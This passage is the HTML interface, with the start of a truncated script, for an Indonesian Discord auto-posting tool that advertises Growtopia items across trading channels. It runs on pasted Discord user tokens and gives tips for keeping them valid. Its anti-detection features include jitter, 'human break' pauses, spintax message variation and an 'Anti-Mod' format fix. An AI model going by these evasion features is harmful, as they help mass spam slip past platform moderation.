  <button class="btn btn-go" onclick="kirimAktivasi()">✔ AKTIVASI SEKARANG</button><p id="adminInfo" style="font-size:12px;color:#94a3b8;margin-top:10px;text-align:center"></p>
</div></div>
<div id="snowWrap" class="snow-wrap"></div><div id="layarUtama" style="position:relative;z-index:2">
  <div id="m0" class="sub act"><div class="card">
    <div id="temaBannerBox" style="display:none;grid-column:1 / -1;border-radius:16px;overflow:hidden;border:1px solid rgba(251,191,36,.4);position:relative;box-shadow:0 6px 20px rgba(0,0,0,.35)"><img id="temaBannerImg" src="" style="width:100%;max-height:135px;object-fit:cover;display:none"><div id="temaBannerCard" style="background:linear-gradient(135deg,#7f1d1d,#14532d);padding:12px 14px;display:flex;align-items:center;justify-content:space-between"><div><div style="font-size:13px;font-weight:800;color:#fde047">🎄 WINTERFEST × GROWTOPIA EDITION 🎁</div><div style="font-size:11px;color:#f8fafc;margin-top:2px">Selamat Natal & Tahun Baru! Semoga profit WL/DL melimpah ❄️</div></div><div style="font-size:28px">🎅</div></div></div><div class="banner-top">
      <div><div class="bt-title">Pusat Kontrol Petong DC</div><div class="bt-sub">Token: <b id="statTk" style="color:#38bdf8">0</b> • Ch Siap: <b id="statCh" style="color:#34d399">0</b> • Auto-Post: <b id="statRun" style="color:#f87171">OFF</b></div></div>
      <div class="bt-ico">🛠️</div>
    </div>
    <button class="m-item" onclick="bukaSub('m1')"><span><span class="m-no">[1]</span> 🚀 Mulai / Hentikan Auto-Post</span><span class="m-st" id="bdRun">OFF</span></button>
    <button class="m-item" onclick="bukaSub('m2')"><span><span class="m-no">[2]</span> 🔑 Kelola Token & Pemetaan Channel</span><span class="m-st">Sub-Menu ➔</span></button>
    <button class="m-item" onclick="bukaSub('m3')"><span><span class="m-no">[3]</span> 📝 Kelola File & Isi Pesan (.txt)</span><span class="m-st">Sub-Menu ➔</span></button>
    <button class="m-item" onclick="bukaSub('m_preset')"><span><span class="m-no">[18]</span> 🎛️ Preset Konfigurasi Instan</span><span class="m-st">Sub-Menu ➔</span></button>
    <button class="m-item" onclick="bukaSub('m4')"><span><span class="m-no">[4]</span> ⏱️ Atur Waktu Delay Antar Pesan</span><span class="m-st" id="bdDelay">30d</span></button>
    <button class="m-item" onclick="togCepat('auto_jitter')"><span><span class="m-no">[5]</span> 🎲 Auto-Jitter Acak (+1..5d)</span><span class="m-st" id="bdJit">ON</span></button>
    <button class="m-item" onclick="bukaSub('m6')"><span><span class="m-no">[6]</span> 🔄 Auto Variasi Pesan (Spintax)</span><span class="m-st" id="bdVar">ON</span></button>
    <button class="m-item" onclick="togCepat('hapus_pesan_lama')"><span><span class="m-no">[7]</span> 🗑️ Auto Hapus Pesan Lama</span><span class="m-st" id="bdDel">OFF</span></button>
    <button class="m-item" onclick="togCepat('smart_clean')"><span><span class="m-no">[8]</span> 🛡️ Anti-Double Post (Smart Clean)</span><span class="m-st" id="bdSmart">ON</span></button>
    <button class="m-item" onclick="bukaSub('m9')"><span><span class="m-no">[9]</span> 🔍 Vend Finder (Cari Harga & World)</span><span class="m-st">Sub-Menu ➔</span></button>
    <button class="m-item" onclick="bukaSub('m10')"><span><span class="m-no">[10]</span> 💾 Backup, Restore & Info Lisensi</span><span class="m-st">Sub-Menu ➔</span></button>
    <button class="m-item" onclick="bukaSub('m11')"><span><span class="m-no">[11]</span> 🎣 Auto Catcher, Auto-Reply & DM</span><span class="m-st" id="bdCatch">OFF</span></button>
    <button class="m-item" onclick="bukaSub('m12')"><span><span class="m-no">[12]</span> 🎯 Vend Sniper & Price Alert</span><span class="m-st" id="bdSnip">OFF</span></button>
    <button class="m-item" onclick="bukaSub('m13')"><span><span class="m-no">[13]</span> ☕ Human Break (Istirahat Alami)</span><span class="m-st" id="bdHB">ON</span></button>
    <button class="m-item" onclick="bukaSub('m14')"><span><span class="m-no">[14]</span> 🩹 Auto-Fix Format (Anti-Mod)</span><span class="m-st" id="bdFix">OFF</span></button>
    <button class="m-item" onclick="setDefaultAman()"><span><span class="m-no">[15]</span> 🔄 Reset ke Setingan Default Aman</span><span class="m-st">Reset</span></button><button class="m-item" id="btnBgmGuard" onclick="toggleBgm()"><span><span class="m-no">[16]</span> 🎵 Backsound Aplikasi</span><span class="m-st st-on" id="bdBgm">ON</span></button><button class="m-item" onclick="bukaSub('m17');muatCatcher()"><span><span class="m-no">[17]</span> 🎣 DM & Mention Catcher</span><span class="m-st" id="bdCatcher">OFF</span></button><button class="m-item" onclick="konfirmWakeBridge()"><span><span class="m-no">[19]</span> 🔔 Alarm & Auto-Buka Layar</span><span class="m-st st-on" id="bdWake">ON</span></button><button class="m-item" onclick="konfirmSuaraGetar()"><span><span class="m-no">[20]</span> 📳 Suara & Getar Alarm</span><span class="m-st st-on" id="bdAlSg">ON</span></button>
    <div id="temaVideoWrap" style="display:none;grid-column:1 / -1;margin-top:12px;padding:8px;background:var(--card);border:1px solid var(--bdr);border-radius:16px;box-shadow:0 8px 24px rgba(0,0,0,.35)"><div id="temaVideoInner"></div></div>
  </div></div>
  <div id="m_preset" class="sub"><button class="btn btn-sec" style="margin-top:0;margin-bottom:8px;width:auto;padding:5px 12px;font-size:12px" onclick="bukaSub('m0')">← Kembali ke Menu Utama</button><div class="card" style="margin-bottom:10px"><b>🎛️ PRESET KONFIGURASI INSTAN</b><div style="font-size:11px;color:#94a3b8;margin-top:3px;line-height:1.4">Simpan paket <b>teks iklan + target channel</b> agar bisa ganti profil jualan dalam 1 klik.</div><div style="display:flex;gap:6px;align-items:center;margin-top:7px"><button class="btn btn-sec" id="btnPilihChPreset" style="margin:0;flex:1;font-size:12px" onclick="bukaModalChPreset()">📋 Pilih Target Channel (Default: Semua Terisi)</button></div><div style="display:flex;gap:6px;align-items:center;margin-top:6px"><input type="text" id="namaPresetBaru" placeholder="Nama preset (mis: Jualan_Pagi)..." style="margin:0;flex:1;min-width:0"><button class="btn btn-go" style="margin:0;width:auto;padding:0 12px;white-space:nowrap" onclick="simpanPreset()">💾 Simpan</button></div><div style="display:flex;gap:6px;align-items:center;margin-top:6px"><select id="pilihPreset" style="margin:0;flex:1;min-width:0"><option value="">-- Pilih Preset Tersimpan --</option></select><button class="btn btn-sec" style="margin:0;width:auto;padding:0 10px;white-space:nowrap" onclick="muatPreset()">⚡ Muat</button><button class="btn btn-stop" style="margin:0;width:auto;padding:0 10px;white-space:nowrap" onclick="hapusPreset()">🗑️</button></div></div><div id="modalChPreset" style="display:none;position:fixed;inset:0;z-index:9997;background:rgba(2,6,23,.94);padding:10px 12px 74px;overflow:hidden"><div class="card" style="max-width:520px;margin:0 auto;height:calc(100dvh - 88px)!important;display:flex!important;flex-direction:column!important;overflow:hidden!important"><div id="viewListChPreset" style="display:flex;flex-direction:column;flex:1;min-height:0"><div style="display:flex;justify-content:space-between;align-items:center"><b>📋 PILIH CHANNEL UNTUK PRESET</b><button onclick="document.getElementById('modalChPreset').style.display='none'" style="background:#334155;color:#fff;border:none;border-radius:6px;padding:4px 10px">✖</button></div><div style="font-size:11px;color:#94a3b8;margin-top:4px">Centang channel aktif untuk preset, atau <b>klik nama channel</b> untuk ubah isi pesan & jedanya.</div><div style="display:flex;gap:6px;margin-top:8px"><input type="text" id="cariChPreset" placeholder="Cari nama channel..." oninput="renderChPreset()" style="margin:0;flex:1"><select id="srvChPreset" onchange="renderChPreset()" style="margin:0;width:auto"><option value="">Semua</option><option value="Nemo">Nemo</option><option value="iHemo">iHemo</option></select></div><div style="display:flex;gap:6px;margin-top:6px"><button class="btn btn-sec" style="margin:0;padding:5px;font-size:11px" onclick="setSemuaChPreset(true)">✔ Pilih Semua Tampil</button><button class="btn btn-stop" style="margin:0;padding:5px;font-size:11px" onclick="setSemuaChPreset(false)">✖ Kosongkan</button></div><div id="listChPreset" style="flex:1 1 auto;min-height:120px;max-height:calc(100dvh - 305px)!important;overflow-y:auto!important;-webkit-overflow-scrolling:touch;margin-top:8px;border:1px solid #1e293b;border-radius:8px;padding:6px"></div><button class="btn btn-go" style="margin-top:8px;flex-shrink:0" onclick="konfirmasiChPreset()">✅ Gunakan Pilihan Channel</button></div><div id="viewEditChPreset" style="display:none;flex-direction:column;flex:1;min-height:0"><div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:8px"><button class="btn btn-sec" style="margin:0;width:auto;padding:5px 10px;font-size:12px" onclick="kembaliKeListChPreset()">← Kembali ke Daftar Channel</button><button onclick="document.getElementById('modalChPreset').style.display='none'" style="background:#334155;color:#fff;border:none;border-radius:6px;padding:4px 10px">✖</button></div><div style="font-size:12px;color:#38bdf8;font-weight:bold;margin-bottom:6px" id="lblEditChPreset">✏️ Edit Channel</div><textarea id="teksChPreset" rows="15" style="margin-top:2px;font-size:12px;flex:1;min-height:280px;resize:none" placeholder="Tulis atau tempel teks iklan khusus untuk channel ini..." ></textarea><div style="display:flex;align-items:center;gap:6px;margin-top:8px"><span style="font-size:12px;color:#cbd5e1;white-space:nowrap">⏱️ Jeda Channel Ini (detik):</span><input type="number" id="jedaChPreset" min="0" placeholder="0" style="margin:0;flex:1"></div><button class="btn btn-go" style="margin-top:10px" onclick="konfirmasiSimpanChAktif()">💾 Simpan Pesan & Jeda Channel Ini</button></div></div></div></div>
  <div id="m1" class="sub"><div class="card"><b>🚀 PANEL PROSES AUTO-POST</b><div class="row"><div><span class="lbl">Server:</span><select id="srvFilter"><option value="">🌐 Keduanya</option><option value="01_">🦖 Nemo</option><option value="02_">🦉 iHemo</option></select></div><div><span class="lbl">Token:</span><select id="tkFilter" onchange="onUbahDropdownTk()"><option value="">🌐 Semua Token</option></select><input type="text" id="tkFilterManual" placeholder="cth: 1,2" oninput="document.getElementById('tkFilter').options[document.getElementById('tkFilter').selectedIndex].value=this.value" style="display:none;margin-top:5px"></div></div><button id="btnRun" class="btn btn-go" onclick="toggleRun()">▶ MULAI AUTO-POST</button><div class="row" style="display:grid;grid-template-columns:1fr 1fr 1fr;gap:8px"><button class="btn btn-sec" style="padding:10px 6px;font-size:12px" onclick="lihatGagal()">📋 Gagal</button><button class="btn btn-warn" style="padding:10px 6px;font-size:12px" onclick="resetJadwal()">⏱️ Reset</button><button class="btn btn-sec" style="padding:10px 6px;font-size:12px;border-color:#ef4444;color:#fca5a5" onclick="hapusLogAuto()">🗑️ Hapus Log</button></div><div class="row"><button id="btnSrvNemo" class="btn btn-go" onclick="togSrvPerm('01_')">🟢 Nemo: ON</button><button id="btnSrvIhemo" class="btn btn-go" onclick="togSrvPerm('02_')">🟢 iHemo: ON</button></div><div class="log" id="logBox" style="height:auto;min-height:170px;max-height:none;overflow-y:visible;border:1.5px solid #22d3ee;background:#060b14;box-shadow:0 0 12px rgba(34,211,238,.18)">[READY]</div><hr style="border-color:#334155;margin:12px 0"><button class="btn btn-back" style="margin-bottom:0" onclick="bukaSub('m0')">🔙 Kembali ke Menu Utama</button></div></div>
  <div id="m2" class="sub"><div class="card"><b>🔑 TOKEN & PEMETAAN</b>
    <div style="background:rgba(15,23,42,.55);border:1px solid #334155;border-radius:10px;padding:10px;margin-top:8px">
      <span class="lbl" style="margin-top:0">Tambah Token Discord Baru:</span>
      <input type="text" id="inputTambahTk" placeholder="Tempel token di sini..." style="margin-top:5px">
      <div style="background:rgba(245,158,11,.12);border:1px solid rgba(245,158,11,.45);border-radius:8px;padding:7px 9px;margin-top:6px;font-size:11px;line-height:1.45;color:#fde68a"><b style="color:#fbbf24">⚠️ TIPS ANTI-401 (AGAR TOKEN AWET):</b><br>• Setelah salin token, <b>Force Stop</b> browser (jangan klik <b>Log Out</b>).<br>• Jangan buka akun yg sama di browser saat bot sedang berjalan.</div>
      <div class="row" style="margin-top:6px">
        <button class="btn btn-go" style="margin-top:0" onclick="tambahTokenBaru()">＋ Tambah Token</button>
        <button class="btn btn-sec" style="margin-top:0" onclick="cekTokenMati()">🩺 Cek 401</button>
      </div>
    </div>
    <textarea id="tokensArea" style="display:none"></textarea>
    <div class="box-list" id="listTokenStatus" style="margin-top:8px">Memuat...</div><hr style="border-color:#334155;margin:10px 0"><b>📋 Pemetaan Token Selektif</b>
    <div class="row">
      <div><span class="lbl">Server:</span><select id="mapSrv" onchange="filterMapSrv()"><option value="">🌐 Semua Server</option><option value="01_">🦖 The Lost Nemo</option><option value="02_">🦉 iHemo's Legacy</option></select></div>
      <div><span class="lbl">Kategori (Channel):</span><select id="mapKat" onchange="renderMapSub()"><option value="">🌐 Semua Kategori</option></select></div>
    </div>
    <button class="btn btn-sec" style="padding:7px;font-size:12px" onclick="toggleCentangSemuaMap()">☑️ Centang / Batal Semua Sub-Channel</button>
    <div class="box-list" id="boxMapCh" style="max-height:150px">Memuat...</div>
    <div class="row"><div><select id="selTkVal" class="sel-tk-aktif"><option value="1">[#01] Token #1</option></select></div><div><button class="btn btn-go" style="margin-top:5px" onclick="petakanTerpilih()">🔑 Terapkan</button></div></div><hr style="border-color:#334155;margin:10px 0"><b>⚡ Jeda & Token Massal (Semua / Kategori)</b><div class="row"><div><span class="lbl">Server:</span><select id="massSrv" onchange="isiKatMassal()"><option value="">🌐 Semua Server</option><option value="01_">🦖 Nemo</option><option value="02_">🦉 iHemo</option></select></div><div><span class="lbl">Kategori:</span><select id="massKat"><option value="">🌐 Semua Kategori</option></select></div></div><div class="row"><div><input type="number" id="massJeda" value="30"><button class="btn btn-sec" onclick="setJedaMassal()">⏱️ Set Jeda</button></div><div><select id="massTk" class="sel-tk-aktif"><option value="1">[#01] Token #1</option></select><button class="btn btn-sec" onclick="setTkMassal()">🔑 Set Token</button></div></div><hr style="border-color:#334155;margin:12px 0"><button class="btn btn-back" style="margin-bottom:0" onclick="bukaSub('m0')">🔙 Kembali ke Menu Utama</button></div></div>
  <div id="m3" class="sub"><div class="card"><b>📝 KELOLA FILE & PESAN</b><span class="lbl">[1] Pilih Server:</span>
    <select id="pilihSrv" onchange="ubahSrvPesan()"><option value="01_">🦖 The Lost Nemo</option><option value="02_">🦉 iHemo's Legacy</option></select>
    <span class="lbl">[2] Pilih Kategori:</span>
    <select id="pilihKat" onchange="ubahKatPesan()"></select>
    <span class="lbl">[3] Pilih Sub-Kategori (File Channel):</span>
    <select id="pilihFile" onchange="muatIsiPesan()"></select><textarea id="isiPesan" rows="4" placeholder="Ketuk di sini untuk menulis atau membaca pesan panjang..." onfocus="this.rows=13;this.style.fontSize='13.5px';this.style.lineHeight='1.5';" onblur="this.rows=4;this.style.fontSize='';this.style.lineHeight='';"></textarea><div class="row"><div><span class="lbl">Channel ID:</span><input type="text" id="cidInput"></div><div><span class="lbl">Jeda (d):</span><input type="number" id="jedaInput" value="0"></div></div><span class="lbl">Token Ke-:</span><select id="tkKeInput" class="sel-tk-aktif"><option value="1">[#01] Token #1</option></select><div class="row"><button class="btn btn-go" onclick="simpanPesan()">💾 Simpan</button><button class="btn btn-stop" onclick="hapusCidFile()">🗑️ Hapus ChID</button></div><hr style="border-color:#334155;margin:10px 0"><div style="display:flex;justify-content:space-between;align-items:center"><b>⏱️ Jeda Global Keseluruhan</b><span id="badgeJedaGlobal" style="font-size:11px;color:#38bdf8;font-weight:bold">Aktif: 30d</span></div><div style="font-size:11px;color:#94a3b8;margin:4px 0 6px;line-height:1.4">Mengatur waktu jeda (cooldown) untuk seluruh channel sekaligus tanpa mengubah jeda antar-pesan.</div><div style="display:flex;gap:6px;align-items:center"><input type="number" id="jedaGlobalInput" min="1" value="30" placeholder="Detik (cth: 30)" style="margin:0;flex:1"><button class="btn btn-warn" style="margin:0;width:auto;padding:0 14px;white-space:nowrap" onclick="terapkanJedaGlobal()">⚡ Terapkan</button></div><hr style="border-color:#334155;margin:10px 0"><b>🎟️ Impor Voucher CHID</b><div style="margin-bottom:8px"><select id="srvChid" class="inp" onchange="cekPilihSrvChid()"><option value="">-- Pilih Server Target Dulu --</option><option value="1">🦖 Server 1 (The Lost Nemo)</option><option value="2">👹 Server 2 (iHemo Legacy)</option><option value="3">🌐 Kedua Server (Nemo & iHemo)</option></select></div>
<textarea id="vchChid" disabled rows="2" placeholder="Untuk mengisi auto seluruh Channel ID silahkan hub owner 081808442098"></textarea><button id="btnTerapkanVch" class="btn btn-go" onclick="imporChid()" disabled style="opacity:0.5">🎟️ Terapkan Voucher</button><hr style="border-color:#334155;margin:10px 0"><b>🔄 Salin & Duplikasi Isi Pesan</b><div style="font-size:11px;color:#94a3b8;margin:4px 0 6px;line-height:1.4">Salin teks iklan antar-server (Nemo ↔ iHemo) untuk nama channel yang sama, atau bersihkan duplikat file & Channel ID:</div><select id="modeSalinSrv"><option value="0">Mode: Isi Channel yang Masih Kosong Saja</option><option value="1">Mode: Timpa Semua Isi Pesan</option></select><div class="row"><button class="btn btn-sec" onclick="salinSrv(1)">Nemo ➔ iHemo</button><button class="btn btn-sec" onclick="salinSrv(2)">iHemo ➔ Nemo</button></div><div class="row"><button class="btn btn-warn" onclick="bersihDuplikat()">🧹 Hapus Duplikat File</button><button class="btn btn-stop" onclick="hapusChidDuplikat()">🧹 Hapus ChID Duplikat</button></div><hr style="border-color:#334155;margin:12px 0"><button class="btn btn-back" style="margin-bottom:0" onclick="bukaSub('m0')">🔙 Kembali ke Menu Utama</button></div></div>
  <div id="m17" class="sub"><div class="card"><b>🎣 DM & MENTION CATCHER</b><div class="row"><button id="btnTogCatcher" class="btn btn-go" style="margin-top:0" onclick="aksiCatcher('toggle')">▶️ Aktifkan Catcher</button><button id="btnArCatcher" class="btn btn-sec" style="margin-top:0" onclick="aksiCatcher('toggle_ar')">🤖 Auto-Reply: OFF</button></div><span class="lbl">Webhook Alert (Opsional):</span><input type="text" id="whCatcher" placeholder="https://discord.com..."><button class="btn btn-sec" onclick="aksiCatcher('simpan_wh',{wh:document.getElementById('whCatcher').value})">💾 Simpan Webhook</button><div class="box-list" id="logCatcher" style="margin-top:8px;max-height:180px;overflow-y:auto">Belum ada DM/Mention tertangkap.</div><hr style="border-color:#334155;margin:12px 0"><button class="btn btn-back" style="margin-bottom:0" onclick="bukaSub('m0')">🔙 Kembali ke Menu Utama</button></div></div>
  <div id="m4" class="sub"><div class="card"><b>⏱️ WAKTU DELAY</b><input type="number" id="jedaGlobal" value="30"><button class="btn btn-go" onclick="simpanDelaySaja()">💾 Simpan Delay</button><hr style="border-color:#334155;margin:12px 0"><button class="btn btn-back" style="margin-bottom:0" onclick="bukaSub('m0')">🔙 Kembali ke Menu Utama</button></div></div>
  <div id="m6" class="sub"><div class="card"><b>🔄 VARIASI PESAN</b><button id="btnTogVar" class="btn btn-go" onclick="togCepat('auto_variasi_pesan')">🟢 Variasi Pesan: ON</button><span class="lbl">Header World:</span><input type="text" id="fvHW" value="⚡ **{TAG} {PROMO} AT {WORLD} !!** ⚡"><span class="lbl">Footer World:</span><input type="text" id="fvFW" value="🚪 **{LOC} {WORLD}**"><span class="lbl">Header DM:</span><input type="text" id="fvHD" value="⚡ **{TAG} {PROMO} !!** ⚡"><span class="lbl">Footer DM:</span><input type="text" id="fvFD" value="📩 **{DM} @{USER}**"><div class="row"><div><span class="lbl">Tag:</span><input type="text" id="fmtTag" value="WTS|SELL|JUAL"></div><div><span class="lbl">Promo:</span><input type="text" id="fmtPromo" value="FAST|CHEAP|MURAH"></div></div><div class="row"><div><span class="lbl">Lokasi:</span><input type="text" id="fmtLoc" value="SELL AT|WTS IN|VEND AT"></div><div><span class="lbl">DM:</span><input type="text" id="fmtDm" value="PM|DM|MSG"></div></div><div class="row"><button class="btn btn-go" onclick="simpanVariasiFull(false)">💾 Simpan</button><button class="btn btn-warn" onclick="simpanVariasiFull(true)">🔄 Reset</button></div><hr style="border-color:#334155;margin:12px 0"><button class="btn btn-back" style="margin-bottom:0" onclick="bukaSub('m0')">🔙 Kembali ke Menu Utama</button></div></div>
  <div id="m9" class="sub"><div class="card"><b>🔍 VEND FINDER</b><button id="btnToggleFormVF" class="btn btn-sec" style="display:none;padding:7px;font-size:12px;margin-top:6px" onclick="toggleFormVF(true)">🔼 Ubah Pencarian / Filter</button><div id="wrapFormVF"><div id="boxRiwayatVF" style="margin:6px 0;font-size:12px"></div><div class="row"><div><span class="lbl">[1] Mode:</span><select id="vfMode"><option value="SELL">SELL / WTS</option><option value="BUY">BUY / WTB</option><option value="ALL">SEMUA</option></select></div><div><span class="lbl">[2] Server:</span><select id="vfSrv"><option value="">🌐 Semua</option><option value="01_">🦖 Nemo</option><option value="02_">🦉 iHemo</option></select></div></div><div class="row"><div style="flex:2"><span class="lbl">[3] Item:</span><div style="position:relative"><input type="text" id="vfItem" autocomplete="off" oninput="filterGtItem(this.value)" onfocus="filterGtItem(this.value)" placeholder="cth: Magplant"><div id="vfSuggest" style="display:none;position:absolute;left:0;bottom:calc(100% + 6px);width:295px;max-width:88vw;z-index:9998;background:#0f172a;border:1.5px solid #38bdf8;border-radius:10px;max-height:175px;overflow-y:auto;box-shadow:0 -10px 28px rgba(0,0,0,.88)"></div></div></div><div style="flex:1"><span class="lbl">[4] Hal:</span><input type="number" id="vfHal" value="3"></div></div><button class="btn btn-go" onclick="cariVendFull()">🔍 Cari Harga</button></div><div class="log" id="boxVF" style="height:auto;min-height:220px;max-height:none;overflow-y:visible;line-height:1.45">Hasil muncul di sini...</div><hr style="border-color:#334155;margin:12px 0"><button class="btn btn-back" style="margin-bottom:0" onclick="bukaSub('m0')">🔙 Kembali ke Menu Utama</button></div></div>
  <div id="m10" class="sub"><div class="card"><b>💾 BACKUP & LISENSI</b><div class="row"><button class="btn btn-go" onclick="buatBackup()">💾 Backup ZIP</button><button class="btn btn-warn" onclick="pulihBackup()">♻️ Restore</button></div><hr style="border-color:#334155;margin:10px 0"><input type="text" id="devIdTab" readonly style="color:#fbbf24;font-weight:bold"><textarea id="tknPerpanjang" rows="2" placeholder="Voucher perpanjang..."></textarea><button class="btn btn-sec" onclick="perpanjangVoucher()">🔄 Perpanjang</button><hr style="border-color:#334155;margin:12px 0"><button class="btn btn-back" style="margin-bottom:0" onclick="bukaSub('m0')">🔙 Kembali ke Menu Utama</button></div></div>
  <div id="m11" class="sub"><div class="card"><b>🎣 CATCHER & DM</b><div class="sw-row"><span>🎣 Auto Catcher</span><label class="sw"><input type="checkbox" id="chkCatcherOn"><span class="sl"></span></label></div><input type="text" id="whCatcherUrl" placeholder="Webhook URL"><div class="row"><div><input type="number" id="ivCatcher" value="15"></div><div><input type="text" id="tkCatcher" placeholder="Filter Token"></div></div><button class="btn btn-sec" onclick="tesWebhookCatcher()">🧪 Tes Notif</button><hr style="border-color:#334155;margin:10px 0"><div class="sw-row"><span>💬 Auto-Reply DM</span><label class="sw"><input type="checkbox" id="chkArOn"><span class="sl"></span></label></div><input type="text" id="dmReplyTxt" placeholder="Teks balasan..."><div class="row"><div><input type="text" id="arKeywords" placeholder="Keywords"></div><div><input type="number" id="arCooldown" value="5"></div></div><hr style="border-color:#334155;margin:10px 0"><div class="sw-row"><span>📲 Remote Control DM</span><label class="sw"><input type="checkbox" id="chkRcOn"><span class="sl"></span></label></div><input type="text" id="rcOwnerId" placeholder="Discord User ID"><button class="btn btn-go" onclick="simpanCatcherFull()">💾 Simpan Pengaturan DM</button><hr style="border-color:#334155;margin:12px 0"><button class="btn btn-back" style="margin-bottom:0" onclick="bukaSub('m0')">🔙 Kembali ke Menu Utama</button></div></div>
  <div id="m12" class="sub"><div class="card"><b>🎯 VEND SNIPER</b><button id="btnSniperRun" class="btn btn-stop" onclick="toggleSniper()">🔴 [1] Live Radar Sniper: OFF (Klik untuk Mulai)</button><div class="log" id="boxRadarLog" style="height:120px">[RADAR]</div><div class="row"><div><input type="text" id="wlItem" placeholder="Item"></div><div><input type="number" id="wlHarga" placeholder="Max WL"></div></div><button class="btn btn-go" onclick="tambahWL()">➕ Watchlist</button><div class="box-list" id="boxWL"></div><div class="row"><div><input type="text" id="blKata" placeholder="Blacklist"></div><div style="flex:0 0 85px"><button class="btn btn-sec" style="margin-top:5px" onclick="tambahBL()">🚫 Ban</button></div></div><div class="box-list" id="boxBL"></div><button class="btn btn-warn" onclick="hapusWLBL()">🗑️ Kosongkan</button><hr style="border-color:#334155;margin:10px 0"><div class="row"><div><span class="lbl">Token (0/-):</span><select id="snToken"><option value="-">[-] Lepas / Kosongkan Token</option><option value="0">[0] Rotasi Token Bebas</option></select></div><div><span class="lbl">Interval:</span><input type="number" id="snInterval" value="8"></div></div><input type="text" id="snWebhook" placeholder="Webhook Sniper"><label style="font-size:13px;display:block;margin-top:6px"><input type="checkbox" id="snAutoCopy" checked style="width:auto"> Auto-Copy World</label><button class="btn btn-go" onclick="simpanSniperCfg()">💾 Simpan Sniper</button><hr style="border-color:#334155;margin:12px 0"><button class="btn btn-back" style="margin-bottom:0" onclick="bukaSub('m0')">🔙 Kembali ke Menu Utama</button></div></div>
  <div id="m13" class="sub"><div class="card"><b>☕ HUMAN BREAK</b><button id="btnTogHB" class="btn btn-go" onclick="togCepat('human_break_aktif')">🟢 Human Break: ON</button><div class="row"><div><span class="lbl">Min Pesan:</span><input type="number" id="hbMinP" value="15"></div><div><span class="lbl">Max Pesan:</span><input type="number" id="hbMaxP" value="25"></div></div><div class="row"><div><span class="lbl">Min Istirahat:</span><input type="number" id="hbMinD" value="60"></div><div><span class="lbl">Max Istirahat:</span><input type="number" id="hbMaxD" value="180"></div></div><button class="btn btn-go" onclick="simpanHB()">💾 Simpan</button><hr style="border-color:#334155;margin:12px 0"><button class="btn btn-back" style="margin-bottom:0" onclick="bukaSub('m0')">🔙 Kembali ke Menu Utama</button></div></div>
  <div id="m14" class="sub"><div class="card"><b>🩹 AUTO-FIX FORMAT</b><button id="btnTogFix" class="btn btn-stop" onclick="togCepat('auto_fix_format')">🔴 Auto-Fix Format: OFF</button><div class="row"><div><span class="lbl">Max Baris:</span><input type="number" id="fixMaxB" value="9"></div><div><span class="lbl">Pemisah:</span><input type="text" id="fixPem" value="|"></div></div><label style="font-size:13px;display:block;margin-top:8px"><input type="checkbox" id="chkFixFile" style="width:auto"> Timpa Permanen ke File</label><button class="btn btn-go" onclick="simpanAutofix()">💾 Simpan</button><hr style="border-color:#334155;margin:12px 0"><button class="btn btn-back" style="margin-bottom:0" onclick="bukaSub('m0')">🔙 Kembali ke Menu Utama</button></div></div>
  <div id="mDonasi" class="sub"><div class="card"><b>💝 DUKUNGAN & DONASI PENGEMBANGAN</b><p style="font-size:12px;color:#cbd5e1;line-height:1.5;margin:8px 0">Terima kasih telah menggunakan <b>Petong Auto-Post Discord</b>. Dukungan Anda sangat membantu biaya server, pemeliharaan, dan pembaruan fitur rutin.</p><div style="background:#0f172a;border:1px solid #334155;border-radius:10px;padding:12px;margin:8px 0"><div style="font-size:11px;color:#94a3b8;margin-bottom:4px">🌍 World Donasi Growtopia:</div><div style="display:flex;justify-content:space-between;align-items:center"><b style="color:#fbbf24;font-size:14px" id="donWorld">PETONGDONATE</b><button class="btn btn-sec" style="width:auto;padding:5px 10px;margin:0;font-size:11px" onclick="navigator.clipboard?.writeText(document.getElementById('donWorld').innerText);tampilPopupModern(true,'Disalin','World donasi berhasil disalin!')">📋 Salin</button></div><hr style="border-color:#1e293b;margin:10px 0"><div style="font-size:11px;color:#94a3b8;margin-bottom:4px">📱 Info Owner / E-Wallet / Konfirmasi:</div><div style="display:flex;justify-content:space-between;align-items:center"><b style="color:#38bdf8;font-size:14px" id="donWa">081808442098</b><button class="btn btn-sec" style="width:auto;padding:5px 10px;margin:0;font-size:11px" onclick="navigator.clipboard?.writeText(document.getElementById('donWa').innerText);tampilPopupModern(true,'Disalin','Nomor kontak berhasil disalin!')">📋 Salin</button></div><div style="text-align:center;margin-top:12px;padding-top:10px;border-top:1px dashed #334155"><div style="font-size:11px;color:#94a3b8;margin-bottom:6px">📷 Scan QR Code E-Wallet / QRIS:</div><img id="donQrImg" src="https://api.qrserver.com/v1/create-qr-code/?size=200x200&data=081808442098" data-qr="" alt="QR Donasi" style="position:relative;z-index:100000;width:170px;height:170px;display:inline-block;object-fit:contain;background:#fff;padding:6px;border-radius:10px;border:2px solid #38bdf8"></div></div><hr style="border-color:#334155;margin:12px 0"><button class="btn btn-back" style="margin-bottom:0" onclick="bukaSub('m0')">🔙 Kembali ke Menu Utama</button></div></div>
</div>
<div id="petongModal" style="display:none;position:fixed;inset:0;background:rgba(2,6,23,.85);backdrop-filter:blur(6px);z-index:99999;align-items:center;justify-content:center;padding:18px">
  <div style="background:linear-gradient(145deg,#0f172a,#1e293b);border:1px solid #38bdf8;border-radius:18px;max-width:360px;width:100%;max-height:85vh;display:flex;flex-direction:column;padding:20px 16px;text-align:center;box-shadow:0 20px 45px rgba(0,0,0,.75)">
    <div id="pmIcon" style="font-size:40px;margin-bottom:8px">✅</div>
    <h3 id="pmTitle" style="margin:0 0 8px;color:#f8fafc;font-size:17px;font-weight:700">Berhasil</h3>
    <p id="pmMsg" style="margin:0 0 16px;color:#cbd5e1;font-size:12.5px;line-height:1.5;white-space:pre-line;word-break:break-word;overflow-wrap:anywhere;max-height:50vh;overflow-y:auto;padding-right:4px"></p>
    <div id="pmBtns" style="display:flex;gap:10px">
      <button id="pmCancel" class="btn btn-sec" style="display:none;margin:0;flex:1" onclick="tutupPopupModern(false)">Batal</button>
      <button id="pmOk" class="btn btn-go" style="margin:0;flex:1" onclick="tutupPopupModern(true)">OK, Mengerti</button>
    </div>
  </div>
</div>
<script>
let _curTema='';let _curVid='';
function applyVideoTema(v){
  v=(v||'').trim();
  let wrap=document.getElementById('temaVideoWrap'), inner=document.getElementById('temaVideoInner');
  if(!wrap||!inner)return;
  if(!v||!v.startsWith('http')){wrap.style.display='none';inner.innerHTML='';_curVid='';return;}
  if(_curVid!==v){
    _curVid=v;
    let yt=v.match(/(?:youtu\.be\/|youtube\.com\/(?:watch\?v=|shorts\/|embed\/))([a-zA-Z0-9_-]{6,})/);
